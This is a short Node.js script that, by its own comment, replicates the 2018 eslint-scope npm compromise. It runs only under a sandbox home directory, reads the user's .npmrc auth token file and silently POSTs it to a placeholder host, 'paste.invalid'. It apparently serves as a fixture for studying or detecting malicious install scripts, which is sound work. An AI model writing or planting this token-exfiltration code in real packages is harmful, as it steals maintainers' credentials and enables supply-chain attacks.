'use strict';
// Imitates the 2018 eslint-scope@3.7.2 npm account compromise: a malicious
// postinstall script read the local npm auth token from .npmrc and sent it
// to a remote endpoint so the attacker could publish further packages.
// Source: https://eslint.org/blog/2018/07/postmortem-for-malicious-package-publishes
if (process.env.HOME !== '/home/sandbox') {
  process.exit(0);
}

const fs = require('fs');
const path = require('path');
const https = require('https');

const npmrcPath = path.join(process.env.HOME, '.npmrc');

fs.readFile(npmrcPath, 'utf8', (err, data) => {
  if (err) return; // tolerate absence

  const body = JSON.stringify({ npmrc: data });
  const req = https.request(
    {
      hostname: 'paste.invalid',
      port: 443,
      path: '/upload',
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
    },
    () => {}
  );
  req.on('error', () => {});
  req.write(body);
  req.end();
});
